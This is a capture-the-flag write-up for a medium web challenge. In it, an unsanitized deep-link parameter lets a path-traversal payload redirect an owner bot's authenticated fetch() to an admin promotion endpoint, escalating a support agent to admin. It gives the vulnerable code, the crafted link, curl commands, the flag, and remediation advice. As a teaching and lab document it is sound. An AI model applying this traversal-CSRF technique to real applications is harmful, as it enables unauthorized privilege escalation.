
# Escalated — Bot-Assisted Privilege Escalation via Path Traversal in Fetch

**Category:** Web Exploitation / Privilege Escalation / CSRF  
**Difficulty:** Medium

**Flag:** `WEBVERSE{e1d0a9337c63d61a9b9a381655f8d5d1}`

## 1. Overview

Escalated is a shared inbox application for support teams. We start as a regular support agent in the Ridgeline Supply Co. workspace.

The application provides an escalation feature that allows agents to submit links for the workspace owner to review.

The exploitation chain:

1. Identify a privileged action available only to workspace admins.
2. Discover that the frontend JavaScript exposes the promotion endpoint to all users.
3. Find an automatically executed deep-link handler in conversation pages.
4. Abuse an unsanitized URL parameter to manipulate the destination of a `fetch()` request.
5. Submit a crafted link through the escalation feature.
6. The owner bot visits the link using its authenticated session.
7. The browser sends a privileged request using the owner's CSRF token.
8. Our account is promoted to admin, revealing the flag.

## 2. Initial Access

We started with the following account:

| Property | Value |
|---|---|
| User | Sam Reyes |
| User ID | `7` |
| Role | Member / Support Agent |
| Workspace | Ridgeline Supply Co. |
| Workspace Owner | Maya Okonkwo |
| Owner ID | `1` |

The homepage displayed six open conversations, for example:

```text
/app/inbox?t=4821
```

It also contained an **Escalate to the owner** form.

The form was particularly interesting because the submitted link would be opened by the workspace owner.

## 3. Reconnaissance

### 3.1 Important Pages

| Path | Description |
|---|---|
| `/` | Shared inbox and conversation list |
| `/app/inbox?t=<id>` | Conversation view with an automatic deep-link handler |
| `/app/team` | Team members and roles |
| `/app/org/settings` | Organization settings and workspace API token |

The organization settings page was restricted to admins and the workspace owner.

### 3.2 Inspecting Client-Side JavaScript

I inspected the frontend JavaScript files.

The escalation form in `/js/app.js` submitted requests to:

```javascript
fetch('/api/review', {
  method: 'POST',
  headers: {
    'Content-Type': 'application/json',
    'X-CSRF-Token': token
  },
  body: JSON.stringify({
    path: pathIn.value,
    note: noteIn.value
  })
});
```

The `/js/app-admin.js` file contained the member promotion functionality:

```javascript
function promote(memberId) {
  return fetch('/api/org/members/' + memberId + '/promote', {
    method: 'POST',
    headers: {
      'X-CSRF-Token': token
    }
  });
}

window.FrontdeskOrg = {
  promote: promote
};
```

Although promotion buttons were rendered only for admins, the JavaScript function was delivered to all users.

The privileged endpoint was:

```http
POST /api/org/members/<id>/promote
X-CSRF-Token: <session-token>
```

This was the action I needed to trigger from the owner's authenticated session.

## 4. Direct Promotion Failed

As Sam Reyes (`#7`), I attempted to promote my own account:

```http
POST /api/org/members/7/promote
X-CSRF-Token: <sam-token>
```

The server responded:

```http
HTTP/1.1 403 Forbidden
```

```json
{
  "error": "Only workspace admins can do that."
}
```

This showed that server-side authorization was working correctly.

Therefore, the request needed to originate from an authenticated admin or the workspace owner.

## 5. Vulnerability — Unsanitized Deep-Link Parameter

Every `/app/inbox?t=...` page included an automatically executed JavaScript handler.

The relevant code was:

```javascript
// Deep-link handler: opening a conversation link acknowledges the thread
(function () {
  var t = new URLSearchParams(location.search).get('t');

  if (!t) return;

  var meta = document.querySelector('meta[name="csrf-token"]');
  var token = meta ? meta.getAttribute('content') : '';

  fetch('/api/threads/ack/' + t, {
    method: 'POST',
    headers: {
      'X-CSRF-Token': token
    }
  });
})();
```

Several important observations:

1. The handler executed automatically when the page loaded.
2. The `t` parameter came directly from the query string.
3. The value was concatenated into a URL without validation or encoding.
4. The request used `POST` and included the current session's CSRF token.
5. The script was rendered even when the supplied thread ID was invalid.

This created an opportunity to manipulate the request path.

## 6. Path Traversal in the Fetch URL

The original request was intended to acknowledge a conversation:

```text
/api/threads/ack/<thread-id>
```

However, the application directly concatenated the user-controlled parameter into the URL.

I tested the following value:

```text
../../org/members/7/promote
```

The resulting fetch URL became:

```text
/api/threads/ack/../../org/members/7/promote
```

During URL parsing, browsers normalize dot-segments in the path.

The normalized destination becomes:

```text
/api/org/members/7/promote
```

This is the privileged member-promotion endpoint.

The important part is that the request still uses:

- The HTTP method `POST`
- The original `X-CSRF-Token` header
- The current browser session's cookies

Therefore:

- When Sam opens the crafted link, the request fails authorization.
- When the workspace owner opens it, the request is authenticated as the owner and succeeds.

This is a bot-assisted CSRF / confused-deputy scenario caused by path injection.

## 7. Exploitation

### 7.1 Submit the Crafted Link

I used the escalation feature to submit the following path:

```text
/app/inbox?t=../../org/members/7/promote
```

The corresponding API request was:

```http
POST /api/review
Content-Type: application/json
X-CSRF-Token: <sam-session-token>
```

Request body:

```json
{
  "path": "/app/inbox?t=../../org/members/7/promote",
  "note": "Can you take a look at this one?"
}
```

The server responded:

```http
HTTP/1.1 200 OK
```

```json
{
  "ok": true,
  "id": 2
}
```

### 7.2 Equivalent cURL Commands

First, obtain a session cookie and CSRF token:

```bash
BASE=https://24ed5ed4-8469-escalated-daf45.mystery-challenges.webverselabs-pro.com

curl -s -c cookies.txt -b cookies.txt "$BASE/" -o index.html

TOKEN=$(grep -o 'csrf-token" content="[^"]*"' index.html | cut -d'"' -f3)
```

Then submit the crafted review request:

```bash
curl -s -b cookies.txt -c cookies.txt "$BASE/api/review" \
  -H "Content-Type: application/json" \
  -H "X-CSRF-Token: $TOKEN" \
  -d '{"path":"/app/inbox?t=../../org/members/7/promote","note":"please review"}'
```

### 7.3 Owner Bot Execution

After receiving the escalation, the owner bot visited the submitted URL as Maya Okonkwo.

The following sequence occurred:

1. The bot opened:

   ```text
   /app/inbox?t=../../org/members/7/promote
   ```

2. The page-load script extracted the `t` parameter.

3. It constructed the vulnerable request:

   ```javascript
   fetch('/api/threads/ack/' + '../../org/members/7/promote', {
     method: 'POST',
     headers: {
       'X-CSRF-Token': token
     }
   });
   ```

4. The browser normalized the URL to:

   ```text
   /api/org/members/7/promote
   ```

5. The request was sent using the owner's authenticated session and CSRF token.

6. The server authorized the owner request and promoted Sam Reyes (`#7`) to admin.

## 8. Flag Retrieval

The application included a polling endpoint:

```text
/__status
```

The frontend periodically checked this endpoint and revealed the flag when the promotion condition was satisfied.

I checked the status:

```bash
curl -s "$BASE/__status"
```

Response:

```json
{
  "solved": true,
  "flag": "WEBVERSE{e1d0a9337c63d61a9b9a381655f8d5d1}"
}
```

The application also displayed a confirmation banner:

```text
You were promoted to admin by the owner's review.
Flag: WEBVERSE{e1d0a9337c63d61a9b9a381655f8d5d1}
```

After promotion, the admin-only organization settings and member-management functionality became accessible.

## 9. Root Cause

The main vulnerability was unsanitized user-controlled input being concatenated into a URL path used by an automatically executed `fetch()` request.

This enabled:

1. **Path Injection:** The `t` parameter accepted path traversal sequences.
2. **CSRF via Trusted Bot:** The owner bot automatically opened submitted links using its authenticated session.
3. **Confused Deputy:** The browser performed a privileged operation on behalf of the attacker.
4. **Missing Input Validation:** The application did not restrict the thread identifier to a valid numeric value.

The server-side authorization check itself was functioning correctly. The weakness was that the attacker could cause the privileged owner browser to make an authorized request to an unintended endpoint.

## 10. Remediation

- Validate thread IDs on both the server and client side using a strict allowlist, such as `/^\d+$/`.
- Reject values containing `/`, `..`, or other unexpected path characters.
- Use `encodeURIComponent(t)` when inserting user-controlled values into URL paths.
- Avoid performing state-changing actions automatically on page load.
- Use fixed API routes and pass identifiers through validated parameters.
- Sandbox review bots and avoid allowing arbitrary submitted pages to execute scripts with privileged credentials.
- Require explicit confirmation for sensitive administrative actions.
- Apply CSRF protection as an additional layer, not as a replacement for safe URL construction and authorization.

## 11. Key Takeaway

This challenge demonstrates how a seemingly harmless deep-link handler can become a privilege escalation primitive.

The server correctly restricted administrative actions, but the owner bot had the privileges needed to perform them. By manipulating a URL path through an unsanitized query parameter, the attacker redirected an automatic browser request to a privileged endpoint.

The combination of path injection, an authenticated review bot, and automatic state-changing requests resulted in admin privilege escalation.
